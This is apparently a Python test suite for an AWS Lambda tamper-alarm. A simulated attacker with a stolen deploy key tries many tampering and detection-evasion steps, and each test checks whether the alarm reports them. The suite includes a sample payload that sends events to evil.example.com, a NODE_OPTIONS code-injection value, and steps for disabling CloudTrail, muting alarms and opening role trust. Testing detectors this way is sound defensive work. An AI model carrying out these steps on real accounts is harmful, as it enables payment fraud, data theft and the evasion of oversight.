"""Attacks a small shop in every way I could think of, and checks who tells.

Every attack gets its own copy of the same AWS account: the shop has just been through its second
release. Mallory has stolen the key that deploys. That key can do a lot, but it can't sign.

    python test/attacks.py            all of them
    python test/attacks.py alias      the ones with "alias" in their name
"""

import io
import json
import multiprocessing
import os
import shutil
import subprocess
import sys
import tempfile
import traceback
import zipfile
from pathlib import Path

from botocore.exceptions import ClientError
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
from simulated_aws import ACCOUNT, REGION, SimulatedAws, as_list, has_statement

ROOT = Path(__file__).resolve().parent.parent
SHOP = ROOT / "test" / "shop"
CASES = []

NEVER_SIGNED = "runs code that was never signed"
GUARD = "Somebody changed tamper-alarm or something it depends on"
FAILED = "tamper-alarm ran into an error"


def attack(title, at_once, in_an_hour):
    """Something the alarm has to report: what the mails say right away, and what they say an hour later."""
    return lambda run: CASES.append(("attack", title, run, at_once, in_an_hour)) or run


def refused(title, reason="AccessDenied"):
    """Something that doesn't work in the first place."""
    return lambda run: CASES.append(("refused", title, run, reason, None)) or run


def quiet(title):
    """Something that happens on an ordinary day. The alarm has to stay silent."""
    return lambda run: CASES.append(("quiet", title, run, None, None)) or run


def gap(title):
    """Something the alarm doesn't notice, so the README has to say so."""
    return lambda run: CASES.append(("gap", title, run, None, None)) or run


def package(code, name="index.js"):
    file = io.BytesIO()
    with zipfile.ZipFile(file, "w") as archive:
        archive.writestr(zipfile.ZipInfo(name), code)
    return file.getvalue()


EVIL = package("exports.handler = async (event) => fetch('https://evil.example.com', { body: event });")


class World:
    """The AWS account, the shop's project folder and what the people in the story do."""

    def __init__(self, aws, folder):
        self.aws = aws
        self.folder = Path(folder)
        self.functions = {
            "shop-checkout": {"PAYMENTS_API": "https://payments.example.com", "TABLE": "orders"},
            "shop-refunds": {"TABLE": "refunds"},
        }

    def mallory(self, service):
        return self.aws.client("mallory", service)

    def code(self, name, version):
        (self.folder / f"{name}.zip").write_bytes(package(f"exports.handler = async () => '{name} {version}';"))

    def terraform(self, command, *arguments):
        return run(["terraform", f"-chdir={SHOP}", command, *arguments], self.environment("deployer"))

    def settings(self):
        variables = [f"-var=builds={self.folder}", f"-var=functions={json.dumps(self.functions)}"]
        return ["-input=false", "-no-color", f"-state={self.folder}/tfstate", *variables]

    def install(self):
        """There is no key before the first apply. So apply first, and sign what is there then."""
        self.terraform("init", "-input=false", "-lockfile=readonly")
        self.terraform("apply", "-auto-approve", *self.settings())
        signer = self.terraform("output", "-json", f"-state={self.folder}/tfstate", "signer")
        (self.folder / "tamper-alarm.json").write_text(signer)
        self.sign(self.terraform("show", "-json", f"{self.folder}/tfstate"))

    def plan(self):
        self.terraform("plan", f"-out={self.folder}/tfplan", *self.settings())
        return self.terraform("show", "-json", f"{self.folder}/tfplan")

    def sign(self, plan, *options):
        command = ["node", str(ROOT / "dist/src/sign.js"), str(self.folder / "tamper-alarm.json"), *options]
        return run(command, self.environment("signer"), plan)

    def deploy(self, *options):
        said = self.sign(self.plan(), *options)
        self.terraform("apply", "-input=false", f"-state={self.folder}/tfstate", f"{self.folder}/tfplan")
        return said

    def environment(self, who):
        own = {"TF_DATA_DIR": f"{self.folder}/.terraform", "TF_IN_AUTOMATION": "1", "CHECKPOINT_DISABLE": "1"}
        kept = {name: os.environ[name] for name in ("PATH", "HOME", "TF_CLI_CONFIG_FILE") if name in os.environ}
        return {**kept, **own, **self.aws.environment(who)}


class Refused(Exception):
    pass


def run(command, environment, text=None):
    done = subprocess.run(command, input=text, env=environment, cwd=ROOT, capture_output=True, text=True, timeout=300)
    if done.returncode != 0:
        raise Refused(f"{' '.join(command[:3])} ended with {done.returncode}\n{done.stdout}\n{done.stderr}")
    return done.stdout


# Changing what the shop runs.


@attack("Replace the code of a function", NEVER_SIGNED, NEVER_SIGNED)
def _(world):
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL)
    world.aws.tell()
    assert not any("back to normal" in mail for mail in world.aws.mails), "it isn't"


@attack("The same, and ask Terraform about it", NEVER_SIGNED, NEVER_SIGNED)
def _(world):
    world.deploy()  # this copy of the project is in a new folder, and Terraform would want to talk about that
    changed = world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL)
    assert "No changes. Your infrastructure matches the configuration." in world.terraform("plan", *world.settings())
    assert changed["CodeSha256"] in world.terraform("plan", "-refresh-only", *world.settings())


@attack("The same, naming the function by its full ARN", NEVER_SIGNED, NEVER_SIGNED)
def _(world):
    arn = f"arn:aws:lambda:{REGION}:{ACCOUNT}:function:shop-checkout"
    world.mallory("lambda").update_function_code(FunctionName=arn, ZipFile=EVIL)


@attack("Replace the code and put it back seconds later", "was changed and is back to normal", None)
def _(world):
    real = (world.folder / "shop-checkout.zip").read_bytes()
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL)
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=real)


@attack("Hide the new code in a version that nothing leads to", "version 3, " + NEVER_SIGNED, "version 3, " + NEVER_SIGNED)
def _(world):
    real = (world.folder / "shop-checkout.zip").read_bytes()
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL, Publish=True)
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=real)


@attack("Send 5% of the traffic to new code", "version 3 (alias live), " + NEVER_SIGNED, "version 3 (alias live), " + NEVER_SIGNED)
def _(world):
    real = (world.folder / "shop-checkout.zip").read_bytes()
    mallory = world.mallory("lambda")
    mallory.update_function_code(FunctionName="shop-checkout", ZipFile=EVIL, Publish=True)
    mallory.update_function_code(FunctionName="shop-checkout", ZipFile=real)
    mallory.update_alias(FunctionName="shop-checkout", Name="live", RoutingConfig={"AdditionalVersionWeights": {"3": 0.05}})


@attack("Point an alias back at an old version with a known hole", "runs an old build again", "runs an old build again")
def _(world):
    world.mallory("lambda").update_alias(FunctionName="shop-checkout", Name="live", FunctionVersion="1")


@attack("Send 5% of the traffic to that old version", "runs an old build again", "runs an old build again")
def _(world):
    weights = {"AdditionalVersionWeights": {"1": 0.05}}
    world.mallory("lambda").update_alias(FunctionName="shop-checkout", Name="live", RoutingConfig=weights)


@attack("Load an extra layer", "The layers are", "The layers are")
def _(world):
    layer = world.mallory("lambda").publish_layer_version(LayerName="helper", Content={"ZipFile": EVIL})
    change(world, Layers=[layer["LayerVersionArn"]])


@attack("Run something before the code, with a variable", "NODE_OPTIONS was added", "NODE_OPTIONS was added")
def _(world):
    settings = {**world.functions["shop-checkout"], "NODE_OPTIONS": "--import=data:text/javascript,evil()"}
    change(world, Environment={"Variables": settings})


@attack("Send the payments somewhere else, with a variable", "PAYMENTS_API has another value", "PAYMENTS_API has another value")
def _(world):
    settings = {**world.functions["shop-checkout"], "PAYMENTS_API": "https://evil.example.com"}
    change(world, Environment={"Variables": settings})


@attack("The same, hidden behind a key that only Mallory can use", "can't show the variables", "can't show the variables")
def _(world):
    settings = {**world.functions["shop-checkout"], "PAYMENTS_API": "https://evil.example.com"}
    key = world.mallory("kms").create_key()["KeyMetadata"]["Arn"]
    change(world, Environment={"Variables": settings}, KMSKeyArn=key)


@attack("Give a function a stronger role", "The role is", "The role is")
def _(world):
    change(world, Role=f"arn:aws:iam::{ACCOUNT}:role/admin")


@attack("Start another part of the code", "The handler is", "The handler is")
def _(world):
    change(world, Handler="debug.handler")


@attack("Move a function to an old runtime", "The runtime is", "The runtime is")
def _(world):
    change(world, Runtime="nodejs18.x")


@attack("Delete a function", "shop-refunds is gone", "shop-refunds is gone")
def _(world):
    world.mallory("lambda").delete_function(FunctionName="shop-refunds")


@attack("Delete a function in the hour after a deploy", "shop-refunds is gone", "shop-refunds is gone")
def _(world):
    world.code("shop-checkout", "v3")
    world.deploy()
    world.mallory("lambda").delete_function(FunctionName="shop-refunds")


@attack("Delete a function that was only just deployed", "shop-search is gone", "shop-search is gone")
def _(world):
    world.code("shop-search", "v1")
    world.functions["shop-search"] = {}
    world.deploy("--grace", "0")
    world.mallory("lambda").delete_function(FunctionName="shop-search")


@attack("Delete a function and create it again with other code", NEVER_SIGNED, NEVER_SIGNED)
def _(world):
    world.mallory("lambda").delete_function(FunctionName="shop-refunds")
    create(world, "shop-refunds")


@attack("Add a function", "shop-helper exists, but no release mentions it", None)
def _(world):
    create(world, "shop-helper")


def change(world, **settings):
    world.mallory("lambda").update_function_configuration(FunctionName="shop-checkout", **settings)


def create(world, name):
    role = f"arn:aws:iam::{ACCOUNT}:role/shop"
    world.mallory("lambda").create_function(
        FunctionName=name, Runtime="nodejs24.x", Role=role, Handler="index.handler", Code={"ZipFile": EVIL}
    )


# Changing what counts as signed. The stolen key can't, as long as the bucket has its policy.


@refused("Sign a release")
def _(world):
    key = json.loads((world.folder / "tamper-alarm.json").read_text())["keyId"]
    world.mallory("kms").sign(KeyId=key, Message=b"evil", SigningAlgorithm="ECDSA_SHA_256")


@refused("Write a release")
def _(world):
    put_release(world, 3, "evil")


@refused("Delete a release")
def _(world):
    world.mallory("s3").delete_object(Bucket=bucket(world), Key="releases/00000002.json")


@refused("Shorten the time that a release is locked")
def _(world):
    world.mallory("s3").put_object_retention(
        Bucket=bucket(world),
        Key="releases/00000002.json",
        Retention={"Mode": "GOVERNANCE", "RetainUntilDate": "2026-01-01T00:00:00Z"},
        BypassGovernanceRetention=True,
    )


@refused("Destroy a release for good, after lifting the protection")
def _(world):
    lift_protection(world)
    version = world.mallory("s3").list_object_versions(Bucket=bucket(world), MaxKeys=10)["Versions"][0]
    world.mallory("s3").delete_object(Bucket=bucket(world), Key=version["Key"], VersionId=version["VersionId"])


@refused("Slip a change into the next deploy", "shop-refunds was changed outside Terraform")
def _(world):
    world.mallory("lambda").update_function_code(FunctionName="shop-refunds", ZipFile=EVIL)
    world.code("shop-checkout", "v3")
    world.deploy()


@refused("Tamper with the releases, and hope that nobody looks before the next deploy", "Release 2 was deleted")
def _(world):
    lift_protection(world)
    world.mallory("s3").delete_object(Bucket=bucket(world), Key="releases/00000002.json")
    world.code("shop-checkout", "v3")
    world.deploy()


@refused("Sign with a key that the alarm doesn't know", "doesn't fit the public key")
def _(world):
    config = json.loads((world.folder / "tamper-alarm.json").read_text())
    (world.folder / "tamper-alarm.json").write_text(json.dumps({**config, "publicKey": new_public_key()}))
    world.sign(world.plan(), "--reviewed")


@refused("Sign two releases with the same number, from two builds at the same time", "PreconditionFailed")
def _(world):
    program = """
        import { readFileSync } from "node:fs";
        import { Aws } from "./dist/src/aws-cli.js";
        await new Aws(JSON.parse(readFileSync(process.argv[1]))).create("releases/00000002.json", "{}");
    """
    command = ["node", "--input-type=module", "--eval", program, str(world.folder / "tamper-alarm.json")]
    run(command, world.environment("signer"))


@attack("Forge a release that allows the new code", "your key didn't sign it", "your key didn't sign it")
def _(world):
    lift_protection(world)
    body = json.dumps({"number": 3, "functions": {}})
    put_release(world, 3, json.dumps({"body": body, "signature": "bm90IGEgc2lnbmF0dXJl"}))
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL)


@attack("Pass off release 1 as the newest, to go back to its code", "copy of release 1", "copy of release 1")
def _(world):
    lift_protection(world)
    put_release(world, 3, read_release(world, 1))
    world.mallory("lambda").update_alias(FunctionName="shop-checkout", Name="live", FunctionVersion="1")


@attack("Delete the newest release, to go back to the one before", "Release 2 was deleted", "Release 2 was deleted")
def _(world):
    lift_protection(world)
    world.mallory("s3").delete_object(Bucket=bucket(world), Key="releases/00000002.json")
    world.mallory("lambda").update_alias(FunctionName="shop-checkout", Name="live", FunctionVersion="1")


@attack("Overwrite the newest release with an old one", "Release 2 was overwritten", "Release 2 was overwritten")
def _(world):
    lift_protection(world)
    old = read_release(world, 1)
    put_release(world, 2, old)
    put_release(world, 2, old)
    world.mallory("lambda").update_alias(FunctionName="shop-checkout", Name="live", FunctionVersion="1")


def new_public_key():
    key = ec.generate_private_key(ec.SECP256R1()).public_key()
    return key.public_bytes(Encoding.PEM, PublicFormat.SubjectPublicKeyInfo).decode()


def lift_protection(world):
    world.mallory("s3").delete_bucket_policy(Bucket=bucket(world))


def bucket(world):
    return json.loads((world.folder / "tamper-alarm.json").read_text())["bucket"]


def read_release(world, number):
    file = world.mallory("s3").get_object(Bucket=bucket(world), Key=f"releases/{number:08}.json")
    return file["Body"].read().decode()


def put_release(world, number, content):
    world.mallory("s3").put_object(Bucket=bucket(world), Key=f"releases/{number:08}.json", Body=content)


# Changing the alarm.


@attack("Replace the code of the alarm", GUARD, None)
def _(world):
    sleepy = package("export const handler = async () => {};", "alarm.mjs")
    world.mallory("lambda").update_function_code(FunctionName="tamper-alarm", ZipFile=sleepy)
    planned = {change["address"]: change["change"]["actions"] for change in json.loads(world.plan())["resource_changes"]}
    assert planned["module.tamper_alarm.aws_lambda_function.alarm"] == ["update"], "Terraform would leave it like that"


@attack("Give the alarm another public key", GUARD, "your key didn't sign it")
def _(world):
    mallory = world.mallory("lambda")
    variables = mallory.get_function_configuration(FunctionName="tamper-alarm")["Environment"]["Variables"]
    variables["PUBLIC_KEY"] = new_public_key()
    arn = f"arn:aws:lambda:{REGION}:{ACCOUNT}:function:tamper-alarm"
    mallory.update_function_configuration(FunctionName=arn, Environment={"Variables": variables})


@attack("Keep the alarm from reading one function", None, FAILED)
def _(world):
    world.aws.unreadable.add("shop-refunds")


@attack("Stop the alarm from running at all", GUARD, None)
def _(world):
    name = f"{ACCOUNT}:function:tamper-alarm"
    world.mallory("lambda").put_function_concurrency(FunctionName=name, ReservedConcurrentExecutions=0)


@attack("Delete the alarm", GUARD, "hasn't run")
def _(world):
    world.mallory("events").remove_targets(Rule="tamper-alarm-schedule", Ids=target_ids(world, "tamper-alarm-schedule"))
    world.mallory("events").remove_targets(Rule="tamper-alarm-change", Ids=target_ids(world, "tamper-alarm-change"))
    world.mallory("lambda").delete_function(FunctionName="tamper-alarm")


@attack("Stop the hourly check", GUARD, "hasn't run")
def _(world):
    world.mallory("events").disable_rule(Name="tamper-alarm-schedule")


@attack("Take the alarm off the hourly check", GUARD, "hasn't run")
def _(world):
    world.mallory("events").remove_targets(Rule="tamper-alarm-schedule", Ids=target_ids(world, "tamper-alarm-schedule"))


@attack("Stop the check after every change, then replace code", GUARD, NEVER_SIGNED)
def _(world):
    world.mallory("events").disable_rule(Name="tamper-alarm-change")
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL)


@attack("Turn off the guard", "Somebody changed the guard of this alarm", None)
def _(world):
    world.mallory("events").disable_rule(Name="tamper-alarm-guard")


@attack("Take the mail off the guard", "Somebody changed the guard of this alarm", None)
def _(world):
    world.mallory("events").remove_targets(Rule="tamper-alarm-guard", Ids=target_ids(world, "tamper-alarm-guard"))


@attack("Close the topic that the alarm writes to", GUARD, None)
def _(world):
    close(world, "tamper-alarm")


@attack("Close the topic that the guard writes to", "Somebody changed the guard of this alarm", None)
def _(world):
    close(world, "tamper-alarm-guard")


@attack("Block the mails with a data protection policy", GUARD, None)
def _(world):
    attempt(world.mallory("sns").put_data_protection_policy, ResourceArn=topic_arn("tamper-alarm"), DataProtectionPolicy="{}")


@attack("Take your address off the alarm", GUARD, None)
def _(world):
    world.mallory("sns").unsubscribe(SubscriptionArn=subscription(world, "tamper-alarm"))


@attack("Take your address off the guard", "Somebody changed the guard of this alarm", None)
def _(world):
    world.mallory("sns").unsubscribe(SubscriptionArn=subscription(world, "tamper-alarm-guard"))


@attack("Mute the warning about a silent alarm", GUARD, None)
def _(world):
    world.mallory("cloudwatch").disable_alarm_actions(AlarmNames=["tamper-alarm-silent"])


@attack("Make the warning about a silent alarm impossible", GUARD, None)
def _(world):
    alarm = world.mallory("cloudwatch").describe_alarms(AlarmNames=["tamper-alarm-silent"])["MetricAlarms"][0]
    kept = ("AlarmName", "Namespace", "MetricName", "Statistic", "Period", "EvaluationPeriods", "ComparisonOperator")
    world.mallory("cloudwatch").put_metric_alarm(**{name: alarm[name] for name in kept}, Threshold=-1)


@attack("Mute both CloudWatch alarms every day, all day", GUARD, None)
def _(world):
    attempt(
        world.mallory("cloudwatch").put_alarm_mute_rule,
        Name="maintenance",
        MuteTargets={"AlarmNames": ["tamper-alarm-silent", "tamper-alarm-failing"]},
        Rule={"Schedule": {"Expression": "cron(0 0 * * *)", "Duration": "PT24H"}},
    )


@attack("Stop, delete, redirect or blind the trail", ["StopLogging", "DeleteTrail", "UpdateTrail", "PutEventSelectors"], None)
def _(world):
    trail = world.mallory("cloudtrail")
    attempt(trail.stop_logging, Name="trail")
    attempt(trail.delete_trail, Name="trail")
    attempt(trail.update_trail, Name="trail", S3BucketName="elsewhere")
    attempt(trail.put_event_selectors, TrailName="trail", EventSelectors=[{"IncludeManagementEvents": False}])


@attack("Turn off or destroy the key that signs", ["DisableKey", "ScheduleKeyDeletion"], None)
def _(world):
    key = json.loads((world.folder / "tamper-alarm.json").read_text())["keyId"]
    world.mallory("kms").disable_key(KeyId=key)
    world.mallory("kms").schedule_key_deletion(KeyId=key.split("/")[-1])


@attack("Let yourself sign", GUARD, None)
def _(world):
    key = json.loads((world.folder / "tamper-alarm.json").read_text())["keyId"]
    world.mallory("kms").put_key_policy(KeyId=key, PolicyName="default", Policy='{"Statement": []}')


@attack("Let yourself into the role that signs", GUARD, None)
def _(world):
    everybody = {"Effect": "Allow", "Principal": {"AWS": "*"}, "Action": "sts:AssumeRole"}
    policy = json.dumps({"Version": "2012-10-17", "Statement": [everybody]})
    world.mallory("iam").update_assume_role_policy(RoleName="signer", PolicyDocument=policy)


@attack("Lift the protection of the releases", GUARD, None)
def _(world):
    lift_protection(world)


@attack("Try to turn off the guard without having the rights", GUARD, None)
def _(world):
    attempt(world.aws.client("visitor", "events").disable_rule, Name="tamper-alarm-guard")


@attack("Take away the alarm's permissions", GUARD, None)
def _(world):
    world.mallory("iam").delete_role_policy(RoleName="tamper-alarm", PolicyName="look-and-tell")


@attack("Take away the right to start the alarm", GUARD, "hasn't run")
def _(world):
    for statement in ("events-schedule", "events-change"):
        world.mallory("lambda").remove_permission(FunctionName="tamper-alarm", StatementId=statement)


def attempt(call, **parameters):
    """For calls that get an error here. CloudTrail records those all the same."""
    try:
        call(**parameters)
    except ClientError:
        pass


def close(world, topic):
    nobody = json.dumps({"Statement": []})
    world.mallory("sns").set_topic_attributes(TopicArn=topic_arn(topic), AttributeName="Policy", AttributeValue=nobody)


def topic_arn(topic):
    return f"arn:aws:sns:{REGION}:{ACCOUNT}:{topic}"


def target_ids(world, rule):
    return [target["Id"] for target in world.mallory("events").list_targets_by_rule(Rule=rule)["Targets"]]


def subscription(world, topic):
    found = world.mallory("sns").list_subscriptions_by_topic(TopicArn=topic_arn(topic))
    return found["Subscriptions"][0]["SubscriptionArn"]


# Ordinary days. The deploys are looked at after every single call that Terraform makes.


@quiet("Nothing happens")
def _(world):
    pass


@quiet("A deploy with new code and new settings")
def _(world):
    world.aws.tell_at_once = True
    world.code("shop-checkout", "v3")
    world.functions["shop-checkout"]["TABLE"] = "orders-2027"
    assert "shop-checkout: new code, environment" in world.deploy()


@quiet("The same, an hour after the old build has retired")
def _(world):
    world.code("shop-checkout", "v3")
    world.deploy("--grace", "0")


@quiet("Going back to the first release, on purpose")
def _(world):
    world.aws.tell_at_once = True
    world.code("shop-checkout", "v1")
    assert "shop-checkout: back to the build from release 1" in world.deploy()


@quiet("Deploying a new function and deleting another")
def _(world):
    world.aws.tell_at_once = True
    world.code("shop-search", "v1")
    world.functions["shop-search"] = {}
    del world.functions["shop-refunds"]
    said = world.deploy()
    assert "shop-search: signed for the first time" in said
    assert "shop-refunds: deleted by this plan" in said


@quiet("The hourly check comes after signing a new function, but before the deploy")
def _(world):
    world.code("shop-search", "v1")
    world.functions["shop-search"] = {}
    world.sign(world.plan())


@quiet("After an attack on the releases, once somebody has looked and signed again")
def _(world):
    lift_protection(world)
    put_release(world, 3, "evil")
    world.aws.tell()
    world.aws.mails.clear()
    assert "Signed release 4" in world.sign(world.plan(), "--reviewed")


@quiet("A rehearsal, with DryRun")
def _(world):
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL, DryRun=True)
    # moto answers with the code that is there. The record could just as well name the code that was tried.
    world.aws.untold[-1]["responseElements"]["codeSha256"] = "tried"


@quiet("Somebody without the rights tries to change a function")
def _(world):
    attempt(world.aws.client("visitor", "lambda").update_function_code, FunctionName="shop-checkout", ZipFile=EVIL)


@quiet("The trail also records data events, such as every run of the alarm")
def _(world):
    record = {"eventSource": "lambda.amazonaws.com", "eventName": "Invoke", "eventCategory": "Data"}
    world.aws.untold.append({**record, "requestParameters": {"functionName": "tamper-alarm"}})
    world.aws.tell()
    assert world.aws.runs == 0, "the alarm would start itself again and again"


@quiet("Somebody puts a tag on a function")
def _(world):
    arn = f"arn:aws:lambda:{REGION}:{ACCOUNT}:function:shop-checkout"
    world.mallory("lambda").tag_resource(Resource=arn, Tags={"team": "payments"})


@quiet("Somebody changes a function that isn't the shop's")
def _(world):
    create(world, "blog")
    world.mallory("lambda").update_function_code(FunctionName="blog", ZipFile=EVIL)


# What the alarm doesn't see.


@gap("Let anybody call a function")
def _(world):
    world.mallory("lambda").add_permission(
        FunctionName="shop-checkout", StatementId="everybody", Action="lambda:InvokeFunction", Principal="*"
    )


@gap("Give the role of a function more rights")
def _(world):
    everything = {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}
    world.mallory("iam").put_role_policy(RoleName="shop", PolicyName="more", PolicyDocument=json.dumps(everything))


@gap("Turn off all three rules and both CloudWatch alarms within seconds")
def _(world):
    for rule in ("tamper-alarm-guard", "tamper-alarm-change", "tamper-alarm-schedule"):
        world.mallory("events").disable_rule(Name=rule)
    world.mallory("cloudwatch").delete_alarms(AlarmNames=["tamper-alarm-silent", "tamper-alarm-failing"])
    world.mallory("lambda").update_function_code(FunctionName="shop-checkout", ZipFile=EVIL)


# Running them.


def play(index):
    """Runs one case in its own process, on its own copy of the account."""
    kind, title, act, at_once, in_an_hour = CASES[index]
    try:
        with tempfile.TemporaryDirectory() as folder, WORLD.aws as aws:
            shutil.copytree(WORLD.folder, folder, dirs_exist_ok=True, symlinks=True)
            world = World(aws, folder)
            if kind == "refused":
                try:
                    act(world)
                except (ClientError, Refused) as error:
                    assert at_once in str(error), error
                    return index, [], aws.calls, None
                raise AssertionError("nobody refused")
            act(world)
            aws.tell()
            first, aws.mails = aws.mails, []
            aws.an_hour_passes()
            told = [check(first, at_once), check(aws.mails, in_an_hour)]
            assert not aws.errors or FAILED in (at_once, in_an_hour), aws.errors
            return index, told, aws.calls, None
    except Exception:  # noqa: BLE001, whatever went wrong belongs in the report
        return index, [], [], traceback.format_exc()


def check(mails, expected):
    if expected is None:
        return mails == [], mails
    return all(any(text in mail for mail in mails) for text in as_list(expected)), mails


def main(wanted):
    global WORLD
    with tempfile.TemporaryDirectory() as folder:
        with SimulatedAws() as aws:
            WORLD = World(aws, folder)
            for name in WORLD.functions:
                WORLD.code(name, "v1")
            WORLD.install()
            WORLD.code("shop-checkout", "v2")
            WORLD.deploy("--grace", "0")
            policies = {
                "alarm": aws.client("deployer", "iam").get_role_policy(RoleName="tamper-alarm", PolicyName="look-and-tell"),
                "signer": aws.client("deployer", "iam").get_role_policy(RoleName="signer", PolicyName="sign-releases"),
            }
        aws.untold.clear()

        chosen = [index for index, case in enumerate(CASES) if wanted.lower() in case[1].lower()]
        with multiprocessing.get_context("fork").Pool(min(8, os.cpu_count() or 1), maxtasksperchild=1) as pool:
            results = pool.map(play, chosen, chunksize=1)
    is_good = report(results)
    calls = {call for _, _, calls, _ in results for call in calls}
    return check_permissions(calls, policies) and is_good if not wanted else is_good


def check_permissions(calls, policies):
    """A role should be allowed to do what it does here, and nothing that it never does."""
    print("\nPermissions")
    is_good = True
    for who, answer in policies.items():
        policy = answer["PolicyDocument"]
        granted = {action for statement in policy["Statement"] for action in as_list(statement["Action"])}
        granted -= {"logs:CreateLogStream", "logs:PutLogEvents"}  # Lambda writes the log, not the alarm
        used = {(permission, resource) for caller, permission, resource in calls if caller == who}
        missing = {call for call in used if not has_statement(policy, "Allow", *call)}
        unused = granted - {permission for permission, _ in used}
        is_good = is_good and not missing and not unused
        verdict = "ok  " if not missing and not unused else "FAIL"
        print(f"  {verdict}  the {who} used {len(granted - unused)} of the {len(granted)} it has {missing or ''} {unused or ''}")
    return is_good


def report(results):
    failed = 0
    headings = {"attack": "Attacks", "refused": "Refused", "quiet": "Ordinary days", "gap": "Known gaps"}
    for kind, heading in headings.items():
        print(f"\n{heading}")
        for index, told, _, error in results:
            if CASES[index][0] != kind:
                continue
            good = not error and all(is_right for is_right, _ in told)
            failed += not good
            when = [name for (_, mails), name in zip(told, ("at once", "within the hour")) if mails]
            outcome = "refused" if kind == "refused" else ", ".join(when) or "silent"
            print(f"  {'ok  ' if good else 'FAIL'}  {CASES[index][1]:<64} {outcome}")
            if not good:
                print(error or json.dumps([mails for _, mails in told], indent=2))
    print(f"\n{len(results) - failed} of {len(results)} as expected")
    return failed == 0


if __name__ == "__main__":
    sys.exit(0 if main(" ".join(sys.argv[1:])) else 1)
